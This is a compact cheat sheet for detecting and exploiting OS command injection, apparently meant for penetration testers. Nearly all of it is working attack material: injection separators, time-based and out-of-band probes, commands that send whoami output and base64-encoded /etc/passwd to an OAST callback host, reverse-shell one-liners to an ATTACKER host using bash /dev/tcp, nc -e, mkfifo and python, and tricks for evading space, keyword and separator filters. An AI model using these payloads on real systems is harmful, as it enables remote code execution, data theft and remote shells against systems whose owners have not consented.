# OS Command Injection

## Detect
- Params that feed a shell: `ping`, `nslookup`, `host`, filename, `cmd`, `exec`, image conversion, PDF, `tar`/`zip`, git, ffmpeg wrappers.
- Separators to append: `; id`, `| id`, `|| id`, `& id`, `&& id`, `$(id)`, `` `id` ``, newline `%0aid`. Try each; look for command output in the response.
- Blind (no output): time-based `; sleep 10`, `| sleep 10`, `$(sleep 10)`, Windows `& ping -n 11 127.0.0.1 &`. Confirm the delay reproduces vs a `sleep 0` control (so a slow endpoint isn't a false positive).
- Out-of-band: `; nslookup OAST` / `; curl http://OAST/$(whoami)` — a DNS/HTTP callback proves blind injection and can exfiltrate output via the subdomain.

## Exploit
- Confirm: `id`, `whoami`, `uname -a`, Windows `whoami`/`systeminfo`.
- Read/exfil: `cat /etc/passwd`, `; curl http://OAST/?d=$(cat /etc/passwd|base64|tr -d "\n")`.
- Shell: `bash -i >& /dev/tcp/ATTACKER/443 0>&1`, `nc -e /bin/sh ATTACKER 443`, `mkfifo` reverse shell, or `python3 -c 'import socket,subprocess,os;...'`.

## Bypass filters
- Blocked spaces: `${IFS}`, `{cat,/etc/passwd}`, `X=$'\t'&&cat$X/etc/passwd`, `<`.
- Blocked keywords: `c""at`, `c\at`, `/???/c?t /???/p??swd`, `$(rev<<<'di')`, base64 `echo Y2F0... | base64 -d | sh`.
- Blocked separators: use `%0a` (newline), backticks, `$()`.

## Verify
- Real command output (`uid=...`, `nt authority`) or an OAST callback carrying `whoami`. That is proof of RCE — highest severity.
